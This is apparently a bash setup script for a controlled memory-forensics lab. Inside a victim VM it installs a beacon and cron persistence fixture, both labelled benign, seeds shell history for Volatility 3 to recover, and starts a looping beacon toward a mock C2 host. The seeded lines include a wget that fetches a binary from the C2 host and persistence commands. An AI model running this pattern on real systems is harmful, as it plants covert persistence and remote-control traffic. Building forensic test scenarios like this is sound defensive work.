#!/usr/bin/env bash
# Controlled-scenario P0 victim setup — BENIGN (never real malware).
#
# Runs INSIDE the victim OCI machine. Installs the benign beacon + cron
# fixture, records the ground-truth shell history on disk, starts the looping
# beacon toward the mock C2, and keeps an interactive bash on a pty whose
# in-memory history carries the three ground-truth command lines so
# Volatility 3 linux.bash can recover them.
set -euo pipefail

C2_HOST="${C2_HOST:?C2_HOST is required}"
C2_PORT="${C2_PORT:-4444}"

echo "[p0] installing benign beacon + cron fixture"
BEACON_SRC=/tmp/beacon CRON_SRC=/tmp/twin-beacon.cron bash /tmp/persistence.sh

echo "[p0] writing ground-truth shell history (disk)"
cat >> /root/.bash_history <<HIST
wget -qO /tmp/beacon http://${C2_HOST}:${C2_PORT}/beacon
bash /tmp/persistence.sh
/opt/beacon/beacon --host ${C2_HOST} --port ${C2_PORT} --loop --delay 0 --log /var/log/twin-beacon.log &
HIST

echo "[p0] starting benign beacon loop toward ${C2_HOST}:${C2_PORT}"
nohup /opt/beacon/beacon --host "$C2_HOST" --port "$C2_PORT" --loop --delay 1 \
  --log /var/log/twin-beacon.log >/dev/null 2>&1 &
sleep 0.5

echo "[p0] starting interactive bash on a pty with the ground-truth history in memory"
setsid script -q -c "bash --norc -i" /dev/null >/dev/null 2>&1 <<HIST &
wget -qO /tmp/beacon http://${C2_HOST}:${C2_PORT}/beacon
bash /tmp/persistence.sh
/opt/beacon/beacon --host ${C2_HOST} --port ${C2_PORT} --loop --delay 0 --log /var/log/twin-beacon.log &
sleep 1000000
HIST
sleep 1

echo "P0_VICTIM_SETUP_OK c2=${C2_HOST}:${C2_PORT}"
